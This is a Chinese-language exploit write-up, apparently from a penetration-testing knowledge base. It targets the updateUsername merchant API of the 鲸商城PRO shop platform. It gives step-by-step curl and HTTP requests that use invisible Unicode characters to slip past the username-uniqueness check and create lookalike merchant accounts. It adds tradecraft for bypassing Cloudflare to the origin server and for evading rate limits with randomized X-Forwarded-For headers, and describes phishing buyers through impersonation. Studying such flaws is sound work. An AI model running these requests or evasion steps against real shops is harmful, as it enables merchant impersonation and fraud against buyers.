# 鲸商城PRO /merchantApi/user/updateUsername —— 用户名唯一性校验被非 ASCII 不可见字符绕过

## 定性

同一用户名在本库中被两类问题影响，别混：

- 字段白名单缺失 / 可改自身 username：见 kb `jingmallpro-merchantapi-updateusername-massassign-agent-adda`（id 1410）。
- **本条**：唯一性校验只处理「同名 / 大小写 / ASCII 空白 / NUL」，不做 Unicode 归一化 → 拼 U+3000、U+200B 即可占用一个与真实商户视觉同名的独立账号。

接口：`POST /index.php/merchantApi/user/updateUsername`，`Merchant-Token` 定位自身记录，
body 只需 `{"username":"<新名>"}`。用户名长度下限 6 字符。

## 前置条件

1. 鲸商城PRO / 同类 ThinkPHP8 多租户商城，商户端 `/merchantApi/` 可达。
2. 任一有效商户 `Merchant-Token`（请求头名 `Merchant-Token`；不是 Bearer，不走 Cookie）。
3. 目标在 CF 后：`curl --noproxy '*'`，必要时 `--resolve <HOST>:443:<ORIGIN_IP>`，
   并建议带 `X-Forwarded-Host` 走源站；间隔 ≥4.2s，逐发随机 `X-Forwarded-For`。
4. 先用 `/merchantApi/user/forget` 存在性 oracle（kb 611）确认要仿冒的用户名真实存在。

## 复现

### 0) 基线：真实占用必须被拒

```http
POST /index.php/merchantApi/user/updateUsername HTTP/1.1
Host: <HOST>
Merchant-Token: <REDACTED>
Content-Type: application/json

{"username":"<他人已占用的 merchant 用户名>"}
```

```json
HTTP 200 / 67B
{"code":0,"msg":"用户名已存在"}
```

没有这一步，后面「修改成功」无法归因到归一化缺失。

### 1) 变体矩阵（串行，≥4s/发）

| 变体 | 构造 | 实测结果 |
|---|---|---|
| 同名 | `<NAME>` | 200/67B `用户名已存在` |
| 大小写 | `Sisi520` | 200/67B `用户名已存在` |
| 前导 ASCII 空格 | `" <NAME>"` | 200/67B `用户名已存在` |
| 后置 ASCII 空格 | `"<NAME> "` | 200/67B `用户名已存在` |
| NUL 截断 | `"<NAME>\u0000"` | 200/67B `用户名已存在` |
| **全角空格 U+3000** | `"<NAME>\u3000"` | **200/61B `{"code":1,"msg":"修改成功"}`** |
| **零宽空格 U+200B** | `"<NAME>\u200b"` | **200/61B `{"code":1,"msg":"修改成功"}`** |

```bash
curl -s --noproxy '*' -X POST "https://<HOST>/index.php/merchantApi/user/updateUsername" \
  -H "Merchant-Token: <TOKEN>" -H 'Content-Type: application/json' \
  -d '{"username":"<NAME>\u3000"}'
```

### 2) 回读（判据是字面值，不是 code）

```bash
curl -s --noproxy '*' -X POST "https://<HOST>/index.php/merchantApi/user/userinfo" \
  -H "Merchant-Token: <TOKEN>" -H 'Content-Type: application/json' -d '{}'
```

`data.username` 含刚追加的不可见字符（`"<NAME>　"` / `"<NAME>\u200b"`）、`data.id` 不变
→ 字符串原样落库。

### 3) canary 回滚

```bash
curl -s --noproxy '*' -X POST "https://<HOST>/index.php/merchantApi/user/updateUsername" \
  -H "Merchant-Token: <TOKEN>" -H 'Content-Type: application/json' \
  -d '{"username":"<原用户名>"}'
```

→ 200/61B 修改成功，回读复原。改名前先记下原名，改完必须回滚。

## 判据清单

| 现象 | 结论 |
|---|---|
| 同名/大小写/ASCII 空白/NUL 全部 67B「用户名已存在」 | 唯一性校验确实存在，可做负控 |
| 仅 U+3000 / U+200B 变体回 61B「修改成功」 | 校验未做 Unicode 归一化，绕过成立 |
| userinfo 回读含不可见字符、id 不变 | 真落库（排除只改前端/只回成功文案） |
| 用变体账号登录 | 登录按 username→uid **精确**解析，进的是变体账号，不是原账号 |
| 大部分变体也被拒 | 目标已做 NFKC / 过滤 Cf、Zs 类字符，本条失效 |

## 影响与边界

- 得到一个与真实商户**页面上完全同名**的独立账号，可用于商户列表/代理关系/订单页的仿冒、
  客服与对账混淆、同形账号钓鱼（诱导下线/买家把款打给"同一个老板"）。
- **不是鉴权绕过，不接管原账号**：变体与原账号是两条独立记录，登录不会折叠，数据互不可见。
- 严重度 low：需要先持有一个合法商户账号，且不产生数据读取或资金写入。

## 失败常见原因

- 一直 67B「用户名已存在」：该变体被拦（或目标已归一化），换 U+200B / U+2060 / U+FEFF 逐个试并记录。
- `用户名不能少于6位`：名字本身不足 6 字符，先补足。
- 401 / 未授权：头名写成 Authorization；或 token 属镜像域 `m.*` 却打主站，换域重登。
- 403 / CF 挑战页：走了系统代理，加 `--noproxy '*'` 或 `--resolve` 钉源站。
- `操作频繁`：X-Forwarded-For 未逐发随机（kb 600）。

## 参考产物

- `/opt/artex/data/tasks/6/i53817/{update_sisi520.raw,variant_log.json}`